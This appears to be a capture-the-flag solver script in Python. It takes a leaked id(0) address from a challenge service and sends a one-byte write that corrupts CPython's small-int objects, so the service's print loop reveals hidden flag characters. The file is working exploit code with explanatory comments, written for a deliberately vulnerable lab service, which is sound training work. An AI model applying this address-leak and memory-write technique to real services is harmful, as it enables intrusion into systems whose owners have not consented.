#!/usr/bin/env python3
# Solver for "Flag Printer 20XX" (TCP service, stdin/stdout).
#
# Leak: the service prints id(0), the address of CPython's static small-int
# object for 0. Small ints are laid out contiguously (stride 32 on 64-bit
# CPython 3.11-3.14) with ob_digit at offset 24, so the object for value k
# lives at id(0) + 32*k and its value byte at +24.
#
# The loop is `for i in range(len("Alpaca{"))` and prints flag[i]. A single
# 1-byte write to a small-int digit changes what the loop sees:
#   mode "hi": set the object for 7 (the range bound) to 11. Loop prints
#              flag[0..6], flag[11] (in the slot of 7), flag[8..10].
#              Gives flag[8], flag[9], flag[10] (and a check of flag[11]).
#   mode "lo": set the object for 6 to 7. Loop prints "Alpaca" + flag[7].
# A single connection cannot read every position: the bound object is also
# the index object for slot 7, so flag[7] needs its own connection.
# Run both modes and merge (see the merge step printed on stderr).
import re
import sys

STRIDE = 32
DIGIT_OFF = 24


def run(mode, inp, out):
    hint = inp.readline().decode("latin-1")
    m = re.search(r"id\(0\)\s*=\s*(\d+)", hint)
    if not m:
        raise SystemExit("could not parse id(0) hint: %r" % hint)
    base = int(m.group(1))
    if mode == "hi":
        target, value = base + 7 * STRIDE + DIGIT_OFF, 11
    else:
        target, value = base + 6 * STRIDE + DIGIT_OFF, 7
    out.write(("%d\n" % target).encode())
    out.write(("%02x\n" % value).encode())
    out.flush()
    rest = inp.read().decode("latin-1")
    k = rest.rfind("(Hex): ")
    return rest[k + len("(Hex): "):] if k >= 0 else rest


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "hi"
    if mode not in ("hi", "lo"):
        sys.stderr.write("usage: solver.py hi|lo\n")
        return 2
    seq = run(mode, sys.stdin.buffer, sys.stdout.buffer)
    sys.stderr.write("MODE %s RECEIVED %r\n" % (mode, seq))
    if mode == "hi" and len(seq) == 11:
        sys.stderr.write("PARTIAL flag[8..10]=%s flag[11]=%s (slot7 shows flag[11])\n"
                         % (seq[8:11], seq[7]))
    if mode == "lo" and len(seq) == 7:
        sys.stderr.write("PARTIAL flag[7]=%s\n" % seq[6])
    return 0


if __name__ == "__main__":
    sys.exit(main())
